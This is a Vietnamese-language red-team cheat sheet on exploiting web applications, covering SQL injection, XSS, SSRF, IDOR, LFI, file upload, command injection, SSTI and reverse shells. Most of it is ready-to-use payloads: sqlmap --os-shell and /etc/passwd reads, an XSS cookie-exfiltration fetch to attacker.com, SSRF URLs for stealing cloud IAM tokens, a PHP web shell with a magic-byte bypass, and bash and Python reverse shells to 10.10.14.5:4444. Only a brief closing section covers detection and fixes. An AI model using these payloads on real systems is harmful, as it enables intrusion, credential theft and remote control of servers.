---
description: "Kỹ thuật khai thác lỗ hổng ứng dụng Web thực chiến (OWASP Top 10 & RCE): SQL Injection, XSS, SSRF, IDOR, LFI/RFI, Unrestricted File Upload, Command Injection, SSTI và Reverse Shell."
---

# Web Exploitation (OWASP)

Ứng dụng Web là bề mặt tấn công phổ biến nhất trên Internet. Mục tiêu của Red Team không chỉ dừng ở việc tìm ra lỗ hổng đơn lẻ, mà là **chuỗi hóa các lỗ hổng (Vulnerability Chaining)** để đạt được quyền đọc dữ liệu nhạy cảm hoặc thực thi mã từ xa (**RCE — Remote Code Execution**).

---

## 1. SQL Injection (SQLi)

Xảy ra khi dữ liệu đầu vào của người dùng được nối trực tiếp vào câu truy vấn cơ sở dữ liệu mà không qua *Prepared Statements / Parameterized Queries*.

### 1.1. Nhận diện & Khai thác thủ công nhanh
* **Kiểm tra lỗi cú pháp:** Chèn `'`, `"`, `' OR '1'='1`, `' AND SLEEP(5)-- -` vào tham số GET/POST, Header (`User-Agent`, `X-Forwarded-For`) hoặc Cookie.
* **UNION-Based SQLi (Xác định số cột & trích xuất dữ liệu):**
  ```sql
  ' ORDER BY 1-- -
  ' ORDER BY 5-- -
  ' UNION SELECT NULL,version(),user(),database(),NULL-- -
  ```
* **Out-of-Band (OOB) SQLi:** Dùng khi ứng dụng không trả về lỗi hay khác biệt thời gian (gửi truy vấn DNS về máy chủ kiểm soát):
  ```sql
  '; EXEC master..xp_dirtree '\\attacker.interact.sh\a'--
  ```

### 1.2. Tự động hóa có kiểm soát với `sqlmap`
```bash
# Lưu raw HTTP request từ Burp Suite ra file req.txt và khai thác
sqlmap -r req.txt -p username --level=3 --risk=2 --batch --dbs

# Đọc file trên hệ thống hoặc thử lấy OS Shell (nếu DB chạy quyền cao)
sqlmap -r req.txt -p id --file-read="/etc/passwd"
sqlmap -r req.txt -p id --os-shell
```

---

## 2. Cross-Site Scripting (XSS) & Chiếm phiên (Session Hijacking)

XSS cho phép chèn mã JavaScript độc hại chạy trên trình duyệt của nạn nhân (đặc biệt giá trị khi nhắm vào tài khoản **Admin**).

* **Payload kiểm chứng cơ bản:**
  ```html
  <script>alert(document.domain)</script>
  <img src=x onerror=alert(1)>
  ```
* **Đánh cắp Cookie / Token (nếu Cookie thiếu cờ `HttpOnly`):**
  ```html
  <script>fetch('[https://attacker.com/log?c=](https://attacker.com/log?c=)' + encodeURIComponent(document.cookie))</script>
  ```
* **Leo thang từ Stored XSS sang Account Takeover:** Nếu cookie có cờ `HttpOnly`, sử dụng JavaScript thực hiện trực tiếp hành động dưới quyền Admin qua `fetch()` (ví dụ: gửi request `POST /api/admin/users` để tạo tài khoản quản trị mới cho Red Team).

---

## 3. Server-Side Request Forgery (SSRF)

Lỗ hổng cho phép ép máy chủ ứng dụng gửi HTTP/network request tới hệ thống nội bộ (`127.0.0.1`, `10.0.0.0/8`, `169.254.169.254`) thay mặt kẻ tấn công.

* **Các tham số thường gặp:** `?url=`, `?webhook=`, `?redirect=`, `?dest=`, `?avatar=`, tính năng xuất PDF từ HTML.
* **Mục tiêu khai thác trọng điểm:**
  1. **Cloud Instance Metadata (Lấy IAM Credentials):**
     * AWS IMDSv1: `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
     * GCP (kèm header `Metadata-Flavor: Google`): `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token`
     * Azure (kèm header `Metadata: true`): `http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/`
  2. **Dịch vụ nội bộ không xác thực:** Quét cổng nội bộ (`http://127.0.0.1:8080`, `http://127.0.0.1:6379` Redis, `http://127.0.0.1:9200` Elasticsearch).
* **Kỹ thuật Bypass bộ lọc IP `127.0.0.1`:** Dùng `http://localhost/`, `http://0.0.0.0/`, `http://[::1]/`, dạng số thập phân `http://2130706433/`, hoặc DNS Rebinding (`127.0.0.1.nip.io`).

---

## 4. Broken Access Control & IDOR

* **IDOR (Insecure Direct Object Reference):** Thay đổi định danh đối tượng (`user_id=1002` -> `user_id=1001`, UUID, tên file) trong URL hoặc JSON Body để xem/sửa/xóa dữ liệu của người dùng khác.
* **Privilege Escalation qua Parameter Tampering:** Thêm các trường đặc quyền vào request cập nhật hồ sơ (`{"username":"vinh","role":"admin","isAdmin":true}`).
* **Bypass phân quyền theo HTTP Method / Path:** Thử đổi `GET` thành `POST`/`PUT`/`HEAD`, hoặc biến đổi đường dẫn (`/admin` -> `/admin/`, `/ADMIN`, `/..;/admin`).

---

## 5. Local File Inclusion (LFI) & Path Traversal

Cho phép đọc các file nhạy cảm trên hệ điều hành của Web Server:

```text
# Linux: đọc user và biến môi trường chứa mật khẩu DB/API
../../../../etc/passwd
../../../../proc/self/environ

# Windows: đọc file hosts và cấu hình IIS
..\..\..\..\Windows\System32\drivers\etc\hosts
..\..\..\..\inetpub\wwwroot\web.config
```

* **PHP Wrappers (Đọc mã nguồn `.php` mà không bị thực thi):**
  ```text
  ?page=php://filter/convert.base64-encode/resource=index.php
  ```
* **Nâng cấp LFI -> RCE (Log Poisoning):** Gửi mã PHP (`<?php system($_GET['cmd']); ?>`) vào trường `User-Agent` để ghi vào `/var/log/nginx/access.log` (hoặc `/var/log/apache2/access.log`), sau đó include chính file log đó qua tham số LFI.

---

## 6. Unrestricted File Upload -> Web Shell

Khi tính năng tải ảnh đại diện hoặc tài liệu không kiểm tra chặt nội dung và đuôi file ở phía Server:

1. **Bypass kiểm tra đuôi file (Extension Filter):**
   * Thử các đuôi thay thế được thực thi: `.php5`, `.phtml`, `.phar` (PHP); `.asp`, `.aspx`, `.cer` (IIS); `.jsp`, `.jspx` (Tomcat).
   * Dùng **Double Extension** (`shell.php.jpg`) hoặc **Null Byte** trên hệ thống cũ (`shell.php%00.jpg`).
2. **Bypass kiểm tra MIME Type & Magic Bytes:**
   * Đổi `Content-Type: image/jpeg` trong Burp Repeater.
   * Chèn header ảnh hợp lệ (`GIF89a;`) vào dòng đầu tiên của file PHP Web Shell:
     ```php
     GIF89a;
     <?php if(isset($_REQUEST['cmd'])){ system($_REQUEST['cmd']); } ?>
     ```
3. **Tải đè file cấu hình Web Server:** Tải lên file `.htaccess` (Apache) hoặc `web.config` (IIS) để ép máy chủ thực thi file `.jpg` như mã PHP/ASPX.

---

## 7. Command Injection, SSTI & Nâng cấp lên Reverse Shell

### 7.1. OS Command Injection & SSTI
* **Command Injection:** Chèn toán tử nối lệnh `;`, `|`, `||`, `&`, `&&`, `` `id` ``, `$(whoami)` vào các tính năng ping IP, xuất file, chuyển đổi định dạng.
* **SSTI (Server-Side Template Injection):** Kiểm tra bằng chuỗi toán học `{{7*7}}` hoặc `${7*7}`. Nếu trang trả về `49`, xác định template engine (Jinja2, Twig, Freemarker) và gọi đối tượng hệ thống để thực thi lệnh.

### 7.2. Nâng cấp từ Web Shell / RCE lên Reverse Shell
Mở listener trên máy tấn công (`nc -lvnp 4444`) và kích hoạt kết nối ngược từ máy chủ nạn nhân:

```bash
# Linux Bash Reverse Shell
bash -c 'bash -i >& /dev/tcp/10.10.14.5/4444 0>&1'

# Linux Python3 Reverse Shell (ổn định khi thiếu bash -i)
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.5",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Nâng cấp thành Interactive TTY Shell đầy đủ phím tắt (Ctrl+C, Tab)
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Nhấn Ctrl+Z, sau đó gõ trên máy attacker:
stty raw -echo; fg
export TERM=xterm
```

---

## Góc nhìn Phòng thủ (Blue Team Detection)
* **Dấu hiệu trên Process Tree:** Tiến trình Web Server (`w3wp.exe`, `nginx`, `apache2`, `php-fpm`, `java`) sinh ra tiến trình shell (`cmd.exe`, `powershell.exe`, `/bin/sh`, `/bin/bash`, `whoami`, `curl`).
* **Dấu hiệu trên Webroot:** Xuất hiện file mới tạo/sửa đổi bất thường trong thư mục tĩnh (`/uploads/`, `/images/`).
* **Khắc phục:** Dùng Parameterized Queries chống SQLi; áp dụng danh sách trắng (Whitelist) cho SSRF và File Upload; lưu file upload ra Object Storage (S3/MinIO) tách biệt khỏi Web Server.